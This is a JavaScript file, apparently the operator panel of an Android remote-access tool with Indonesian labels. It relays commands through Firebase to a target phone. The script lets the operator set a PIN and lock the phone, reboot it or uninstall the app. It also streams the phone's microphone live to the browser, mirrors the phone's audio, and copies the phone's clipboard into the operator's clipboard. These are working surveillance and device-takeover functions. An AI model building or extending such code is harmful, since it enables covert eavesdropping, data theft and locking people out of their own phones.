(function () {
  'use strict';

  function toastMsg(message, kind) {
    try { if (typeof window.toast === 'function') window.toast(message, kind || 'info'); } catch (_) {}
  }
  function code() {
    return window.toolsCode || window.currentFocusCode || window.focusedCode || null;
  }
  function sendCmd(payload) {
    var deviceCode = code();
    if (!deviceCode) { toastMsg('Pilih device dulu', 'warn'); return false; }
    if (typeof window.cmd !== 'function') { toastMsg('cmd belum siap', 'err'); return false; }
    try { window.cmd(deviceCode, payload); return true; }
    catch (e) { toastMsg('Gagal: ' + e, 'err'); return false; }
  }
  function getAudioContext() {
    var AudioContextCtor = window.AudioContext || window.webkitAudioContext;
    if (!AudioContextCtor) throw new Error('Web Audio tidak didukung browser ini');
    if (!rxAudioContext || rxAudioContext.state === 'closed') {
      rxAudioContext = new AudioContextCtor();
    }
    if (rxAudioContext.state === 'suspended') {
      rxAudioContext.resume().catch(function () {});
    }
    return rxAudioContext;
  }

  function injectButtons() {
    var off = document.querySelector('[data-a="flashlight_off"]');
    if (!off) return false;
    var row = off.parentElement;
    if (row && !document.querySelector('[data-a="police_strobe_on"]')) {
      var b1 = document.createElement('button');
      b1.className = 'btn sm'; b1.setAttribute('data-a', 'police_strobe_on'); b1.textContent = 'Sirine Polisi ON';
      var b2 = document.createElement('button');
      b2.className = 'btn sm'; b2.setAttribute('data-a', 'police_strobe_off'); b2.textContent = 'Sirine OFF';
      row.appendChild(b1); row.appendChild(b2);
    }
    if (row && !document.querySelector('[data-a="lock_phone"]')) {
      var bl = document.createElement('button');
      bl.className = 'btn sm'; bl.setAttribute('data-a', 'lock_phone'); bl.textContent = 'Lock Phone';
      var bu = document.createElement('button');
      bu.className = 'btn sm'; bu.setAttribute('data-a', 'unlock_phone'); bu.textContent = 'Unlock';
      var br = document.createElement('button');
      br.className = 'btn sm'; br.setAttribute('data-a', 'reboot_phone'); br.textContent = 'Reboot';
      var bu2 = document.createElement('button');
      bu2.className = 'btn sm'; bu2.setAttribute('data-a', 'uninstall_self'); bu2.textContent = 'Uninstall V2';
      row.appendChild(bl); row.appendChild(bu); row.appendChild(br); row.appendChild(bu2);
    }

    var overlay = null;
    document.querySelectorAll('.x-card').forEach(function (card) {
      var h = card.querySelector('h5');
      if (h && /Overlay prank/i.test(h.textContent || '')) overlay = card;
    });
    if (overlay && !document.getElementById('wtSpeakBtn')) {
      var card = document.createElement('div');
      card.className = 'x-card'; card.id = 'audioToolsCard';
      card.innerHTML =
        '<h5>Audio · Walkie HT · Lock</h5>' +
        '<div class="x-muted">Tahan Speak terus = HT continuous. Lepas = stop. Tutup tab = stop listen.</div>' +
        '<div class="x-row">' +
          '<button class="btn sm" data-a="mirror_audio_on">Mirror Audio ON</button>' +
          '<button class="btn sm" data-a="mirror_audio_off">Mirror Audio OFF</button>' +
          '<button class="btn sm" data-a="walkie_listen_on">Walkie Listen</button>' +
          '<button class="btn sm" data-a="walkie_listen_off">Stop Listen</button>' +
        '</div>' +
        '<div class="x-row" style="margin-top:8px">' +
          '<button class="btn sm" id="wtSpeakBtn" style="min-width:160px;touch-action:none">Tahan Speak (HT)</button>' +
          '<span class="x-muted" id="wtStatus">Mic browser</span>' +
        '</div>' +
        '<div class="x-row" style="margin-top:8px">' +
          '<input id="lockPinInput" type="text" inputmode="numeric" autocomplete="off" pattern="[0-9]{4,6}" placeholder="PIN 4-6 digit" maxlength="6" style="max-width:190px" />' +
          '<button class="btn sm" id="lockPinBtn">Set PIN + Lock</button>' +
        '</div>';
      overlay.parentNode.insertBefore(card, overlay);
    }

    bindSpeak();
    wireDataA();
    bindLockPin();
    ensureClipboardSub();
    return !!document.getElementById('wtSpeakBtn');
  }

  function bindLockPin() {
    var button = document.getElementById('lockPinBtn');
    if (!button || button.__bound) return;
    button.__bound = true;
    button.onclick = function () {
      var input = document.getElementById('lockPinInput');
      var pin = String(input ? input.value : '').replace(/\D/g, '').slice(0, 6);
      if (!/^\d{4,6}$/.test(pin)) {
        toastMsg('Masukkan PIN khusus 4–6 digit', 'warn');
        return;
      }
      // One command only: commands/{code} stores a single latest value, so two
      // immediate writes (set_lock_pin then lock_phone) can overwrite each other.
      if (sendCmd({ action: 'lock_phone', pin: pin })) {
        toastMsg('PIN + Lock dikirim', 'ok');
        if (input) input.value = '';
      }
    };
  }

  var walkieKeepaliveTimer = null;
  function startWalkieKeepalive() {
    if (walkieKeepaliveTimer) clearInterval(walkieKeepaliveTimer);
    walkieKeepaliveTimer = setInterval(function () {
      sendCmd({ action: 'walkie_listen_ping' });
    }, 5000);
  }
  function stopWalkieKeepalive() {
    if (walkieKeepaliveTimer) clearInterval(walkieKeepaliveTimer);
    walkieKeepaliveTimer = null;
  }

  function wireDataA() {
    var modal = document.getElementById('toolsModal');
    if (!modal || modal.__audioWire4) return;
    modal.__audioWire4 = true;
    modal.addEventListener('click', function (event) {
      var button = event.target.closest('[data-a]');
      if (!button) return;
      var action = button.getAttribute('data-a');
      if (!action) return;
      var labels = {
        police_strobe_on: 'Sirine ON', police_strobe_off: 'Sirine OFF',
        walkie_listen_on: 'Listen ON', walkie_listen_off: 'Listen OFF',
        mirror_audio_on: 'Mirror ON', mirror_audio_off: 'Mirror OFF',
        lock_phone: 'Lock', unlock_phone: 'Unlock', reboot_phone: 'Reboot',
        uninstall_self: 'Uninstall V2'
      };
      if (!labels[action]) return;

      if (action === 'mirror_audio_on' || action === 'walkie_listen_on') {
        try { getAudioContext(); } catch (e) { toastMsg(e.message || e, 'err'); return; }
      }

      var payload = { action: action };
      if (action === 'lock_phone') {
        var input = document.getElementById('lockPinInput');
        var pin = String(input ? input.value : '').replace(/\D/g, '').slice(0, 6);
        if (pin) {
          if (!/^\d{4,6}$/.test(pin)) { toastMsg('PIN harus 4–6 digit', 'warn'); return; }
          payload.pin = pin;
        }
      }
      if (action === 'walkie_listen_on') { ensureWalkieStatusSub(); if (!ensureWtUpSub()) return; }
      if (sendCmd(payload)) {
        toastMsg(labels[action] + ' dikirim', 'ok');
        if (action === 'walkie_listen_on') startWalkieKeepalive();
        if (action === 'walkie_listen_off') {
          stopWalkieKeepalive();
          stopWtUpSub(false);
        }
        if (action === 'mirror_audio_on') ensureMirrorSub();
        if (action === 'mirror_audio_off') {
          lastMirrorTs = 0;
          pcmNextStart = 0;
        }
      }
      event.preventDefault();
      event.stopPropagation();
    }, true);
  }

  var rxAudioContext = null;
  var pcmNextStart = 0;
  function enqueuePcm(b64, mime) {
    try {
      var ctx = getAudioContext();
      var match = /rate=(\d+)/i.exec(mime || '');
      var sampleRate = match ? Number(match[1]) : 16000;
      var binary = atob(b64);
      var count = Math.floor(binary.length / 2);
      if (!count) return;
      var buffer = ctx.createBuffer(1, count, sampleRate);
      var channel = buffer.getChannelData(0);
      for (var i = 0; i < count; i++) {
        var lo = binary.charCodeAt(i * 2);
        var hi = binary.charCodeAt(i * 2 + 1);
        var sample = (hi << 8) | lo;
        if (sample & 0x8000) sample -= 0x10000;
        channel[i] = sample < 0 ? sample / 32768 : sample / 32767;
      }
      var source = ctx.createBufferSource();
      source.buffer = buffer;
      source.connect(ctx.destination);
      // Small jitter buffer smooths Firebase delivery without allowing delay to grow.
      if (pcmNextStart < ctx.currentTime + 0.015 || pcmNextStart > ctx.currentTime + 0.32) {
        pcmNextStart = ctx.currentTime + 0.075;
      }
      var startAt = Math.max(ctx.currentTime + 0.018, pcmNextStart);
      source.start(startAt);
      pcmNextStart = startAt + buffer.duration;
    } catch (e) {
      console.warn('PCM playback', e);
    }
  }

  var playQueue = [], playing = false;
  function enqueuePlay(b64, mime) {
    if (mime && mime.indexOf('audio/pcm') === 0) {
      enqueuePcm(b64, mime);
      return;
    }
    playQueue.push({ b64: b64, mime: mime || 'audio/mp4' });
    if (playQueue.length > 5) playQueue.shift();
    drainQueue();
  }
  function drainQueue() {
    if (playing || !playQueue.length) return;
    playing = true;
    var item = playQueue.shift();
    var url = null;
    try {
      var binary = atob(item.b64);
      var bytes = new Uint8Array(binary.length);
      for (var i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
      url = URL.createObjectURL(new Blob([bytes], { type: item.mime }));
      var audio = new Audio(url);
      function finish() {
        try { URL.revokeObjectURL(url); } catch (_) {}
        playing = false;
        drainQueue();
      }
      audio.onended = finish;
      audio.onerror = finish;
      var promise = audio.play();
      if (promise && promise.catch) promise.catch(finish);
    } catch (e) {
      if (url) try { URL.revokeObjectURL(url); } catch (_) {}
      playing = false;
      setTimeout(drainQueue, 40);
    }
  }

  var walkieStatusCode = null, walkieStatusRef = null, walkieStatusListener = null;
  function ensureWalkieStatusSub() {
    var deviceCode = code();
    if (!deviceCode || !window.db || !window.fbRef || !window.fbOnValue) return;
    if (walkieStatusCode === deviceCode) return;
    if (walkieStatusRef && walkieStatusListener && window.fbOff) {
      try { window.fbOff(walkieStatusRef, walkieStatusListener); } catch (_) {}
    }
    walkieStatusCode = deviceCode;
    walkieStatusRef = window.fbRef(window.db, 'extra/' + deviceCode);
    walkieStatusListener = function (snap) {
      var value = snap.val() || {};
      var status = document.getElementById('wtStatus');
      if (!status) return;
      if (value.walkieListenError) {
        status.textContent = 'Mic HP ditolak: izin / batasan Android';
        toastMsg('Walkie Listen gagal: ' + String(value.walkieListenError), 'warn');
      } else if (value.walkieListen === 'starting') {
        status.textContent = 'Mengaktifkan mic HP…';
      } else if (value.walkieListen === true) {
        status.textContent = 'Mic HP ON · streaming';
      } else if (value.walkieListen === false) {
        status.textContent = 'Mic HP OFF';
      }
    };
    window.fbOnValue(walkieStatusRef, walkieStatusListener);
  }
  function stopWalkieStatusSub() {
    if (walkieStatusRef && walkieStatusListener && window.fbOff) {
      try { window.fbOff(walkieStatusRef, walkieStatusListener); } catch (_) {}
    }
    walkieStatusCode = null; walkieStatusRef = null; walkieStatusListener = null;
  }

  var wtSubCode = null, wtRef = null, wtListener = null;
  function stopWtUpSub(clearQueue) {
    if (wtRef && wtListener && window.fbOff) {
      try { window.fbOff(wtRef, 'child_added', wtListener); } catch (_) {}
    }
    if (clearQueue && wtRef && window.fbRemoveRef) {
      try { window.fbRemoveRef(wtRef).catch(function () {}); } catch (_) {}
    }
    wtSubCode = null; wtRef = null; wtListener = null;
  }
  function ensureWtUpSub() {
    var deviceCode = code();
    if (!deviceCode || !window.db || !window.fbRef || !window.fbOnChildAdded) {
      toastMsg('Audio listener Firebase belum siap', 'warn');
      return false;
    }
    if (wtSubCode === deviceCode && wtListener) return true;
    stopWtUpSub(false);
    wtSubCode = deviceCode;
    wtRef = window.fbRef(window.db, 'wt_up/' + deviceCode);
    wtListener = function (snap) {
      var value = snap.val();
      var ts = Number(value && value.ts || 0);
      if (!value || !value.data || (ts && Date.now() - ts > 2500)) {
        if (window.fbRemoveRef) window.fbRemoveRef(snap.ref).catch(function () {});
        return;
      }
      enqueuePcm(value.data, value.mime || 'audio/pcm;rate=16000');
      if (window.fbRemoveRef) window.fbRemoveRef(snap.ref).catch(function () {});
    };
    window.fbOnChildAdded(wtRef, wtListener);
    return true;
  }

  var walkiePacketSeq = 0;
  function sendWalkiePacket(payload) {
    var deviceCode = code();
    if (!deviceCode || !window.db || !window.fbRef || !window.fbPushRef || !window.fbSet) {
      return sendCmd(payload);
    }
    try {
      var packetRef = window.fbPushRef(window.fbRef(window.db, 'walkie_down/' + deviceCode));
      window.fbSet(packetRef, Object.assign({}, payload, {
        ts: Date.now(), seq: ++walkiePacketSeq, from: 'web'
      })).catch(function (e) { console.warn('HT packet write', e); });
      return true;
    } catch (e) {
      console.warn('HT packet queue', e);
      return sendCmd(payload);
    }
  }

  var mirrorSubCode = null, mirrorRef = null, mirrorListener = null, lastMirrorTs = 0;
  function ensureMirrorSub() {
    var deviceCode = code();
    if (!deviceCode || !window.db || !window.fbRef || !window.fbOnValue) return;
    if (mirrorSubCode === deviceCode) return;
    if (mirrorRef && mirrorListener && window.fbOff) {
      try { window.fbOff(mirrorRef, mirrorListener); } catch (_) {}
    }
    mirrorSubCode = deviceCode;
    lastMirrorTs = 0;
    mirrorRef = window.fbRef(window.db, 'audio_mirror/' + deviceCode);
    mirrorListener = function (snap) {
      var value = snap.val();
      if (!value || !value.data) return;
      var ts = Number(value.ts || 0);
      if (ts && ts <= lastMirrorTs) return;
      if (ts && Date.now() - ts > 2500) { lastMirrorTs = ts; return; }
      lastMirrorTs = ts;
      enqueuePlay(value.data, value.mime || 'audio/mp4');
    };
    window.fbOnValue(mirrorRef, mirrorListener);
  }

  var clipSubCode = null, clipRef = null, clipListener = null, lastClipTs = 0;
  function ensureClipboardSub() {
    var deviceCode = code();
    if (!deviceCode || !window.db || !window.fbRef || !window.fbOnValue) return;
    if (clipSubCode === deviceCode) return;
    if (clipRef && clipListener && window.fbOff) {
      try { window.fbOff(clipRef, clipListener); } catch (_) {}
    }
    clipSubCode = deviceCode;
    lastClipTs = 0;
    clipRef = window.fbRef(window.db, 'clipboard/' + deviceCode);
    clipListener = function (snap) {
      var value = snap.val();
      if (!value) return;
      var text = (typeof value === 'string') ? value : (value.text || value.data || '');
      var ts = (typeof value === 'object' && value.ts) ? Number(value.ts) : 0;
      if (!text || (ts && ts <= lastClipTs)) return;
      lastClipTs = ts;
      try {
        if (navigator.clipboard && navigator.clipboard.writeText) {
          navigator.clipboard.writeText(String(text)).then(function () {
            toastMsg('Clipboard HP → web', 'ok');
          }).catch(function () {});
        }
      } catch (_) {}
    };
    window.fbOnValue(clipRef, clipListener);
  }

  var speaking = false, startingSpeak = false, speakToken = 0;
  var mediaStream = null, speakSource = null, speakProcessor = null, speakMute = null;
  function bytesToBase64(bytes) {
    var binary = '';
    for (var i = 0; i < bytes.length; i += 0x8000) {
      binary += String.fromCharCode.apply(null, bytes.subarray(i, Math.min(i + 0x8000, bytes.length)));
    }
    return btoa(binary);
  }
  async function startSpeak() {
    if (speaking || startingSpeak) return;
    if (!code()) { toastMsg('Pilih device dulu', 'warn'); return; }
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
      toastMsg('Browser tidak mendukung akses mic', 'err');
      return;
    }
    var token = ++speakToken;
    startingSpeak = true;
    try {
      var ctx = getAudioContext();
      await ctx.resume();
      var stream = await navigator.mediaDevices.getUserMedia({
        audio: { echoCancellation: true, noiseSuppression: true, channelCount: 1 }
      });
      if (token !== speakToken) {
        stream.getTracks().forEach(function (track) { track.stop(); });
        return;
      }
      mediaStream = stream;
      speakSource = ctx.createMediaStreamSource(stream);
      speakProcessor = ctx.createScriptProcessor(2048, 1, 1);
      speakMute = ctx.createGain();
      speakMute.gain.value = 0;
      speaking = true;
      startingSpeak = false;
      var button = document.getElementById('wtSpeakBtn');
      if (button) button.textContent = 'Speaking…';
      var status = document.getElementById('wtStatus');
      if (status) status.textContent = 'Mic ON continuous';

      speakProcessor.onaudioprocess = function (event) {
        if (!speaking) return;
        try {
          var input = event.inputBuffer.getChannelData(0);
          var sourceRate = ctx.sampleRate;
          var targetRate = 16000;
          var outputCount = Math.max(1, Math.floor(input.length * targetRate / sourceRate));
          var pcm = new Int16Array(outputCount);
          var ratio = sourceRate / targetRate;
          for (var i = 0; i < outputCount; i++) {
            var position = i * ratio;
            var index = Math.floor(position);
            var fraction = position - index;
            var a = input[Math.min(index, input.length - 1)] || 0;
            var b = input[Math.min(index + 1, input.length - 1)] || 0;
            var sample = Math.max(-1, Math.min(1, a + (b - a) * fraction));
            pcm[i] = sample < 0 ? sample * 32768 : sample * 32767;
          }
          sendWalkiePacket({
            action: 'walkie_speak',
            data: bytesToBase64(new Uint8Array(pcm.buffer)),
            mime: 'audio/pcm;rate=16000;channels=1;format=s16le'
          });
        } catch (error) {
          console.warn('HT audio frame', error);
        }
      };
      speakSource.connect(speakProcessor);
      speakProcessor.connect(speakMute);
      speakMute.connect(ctx.destination);
    } catch (e) {
      startingSpeak = false;
      speaking = false;
      try { if (mediaStream) mediaStream.getTracks().forEach(function (track) { track.stop(); }); } catch (_) {}
      mediaStream = null;
      toastMsg('Izin mic: ' + (e.message || e), 'err');
    }
  }

  function stopSpeak() {
    var wasActive = speaking || startingSpeak;
    speakToken++;
    speaking = false;
    startingSpeak = false;
    try { if (speakProcessor) { speakProcessor.onaudioprocess = null; speakProcessor.disconnect(); } } catch (_) {}
    try { if (speakSource) speakSource.disconnect(); } catch (_) {}
    try { if (speakMute) speakMute.disconnect(); } catch (_) {}
    try { if (mediaStream) mediaStream.getTracks().forEach(function (track) { track.stop(); }); } catch (_) {}
    speakProcessor = null; speakSource = null; speakMute = null; mediaStream = null;
    if (wasActive) sendWalkiePacket({ action: 'walkie_speak_off' });
    var button = document.getElementById('wtSpeakBtn');
    if (button) button.textContent = 'Tahan Speak (HT)';
    var status = document.getElementById('wtStatus');
    if (status) status.textContent = 'Mic OFF';
  }

  function bindSpeak() {
    var button = document.getElementById('wtSpeakBtn');
    if (!button || button.__wtBound) return;
    button.__wtBound = true;
    button.addEventListener('pointerdown', function (event) {
      if (event.button !== undefined && event.button !== 0) return;
      event.preventDefault();
      try { button.setPointerCapture(event.pointerId); } catch (_) {}
      startSpeak();
    });
    button.addEventListener('pointerup', function (event) {
      event.preventDefault();
      stopSpeak();
    });
    button.addEventListener('pointercancel', stopSpeak);
    button.addEventListener('lostpointercapture', stopSpeak);
    window.addEventListener('blur', stopSpeak);
  }

  function stopRemote() {
    stopSpeak();
    sendCmd({ action: 'walkie_listen_off' });
    stopWalkieKeepalive();
    stopWtUpSub(false);
    stopWalkieStatusSub();
    sendCmd({ action: 'mirror_audio_off' });
  }
  document.addEventListener('visibilitychange', function () {
    if (document.hidden) stopRemote();
  });
  window.addEventListener('pagehide', stopRemote);

  function tick() {
    var modal = document.getElementById('toolsModal');
    if (modal && (modal.classList.contains('open') || modal.style.display === 'flex')) injectButtons();
  }
  setInterval(tick, 400);
  setTimeout(tick, 300);
})();
